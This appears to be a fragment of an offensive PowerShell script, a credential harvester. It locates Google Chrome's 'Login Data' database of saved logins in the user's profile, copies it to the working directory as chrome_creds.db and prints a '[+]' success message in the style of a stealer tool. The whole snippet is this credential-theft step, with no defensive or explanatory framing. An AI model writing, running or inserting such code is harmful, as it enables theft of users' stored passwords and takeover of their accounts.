$chromePath = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data"
if (Test-Path $chromePath) {
    Copy-Item $chromePath -Destination .\chrome_creds.db
    Write-Host "[+] Chrome credentials database copied" -ForegroundColor Green
}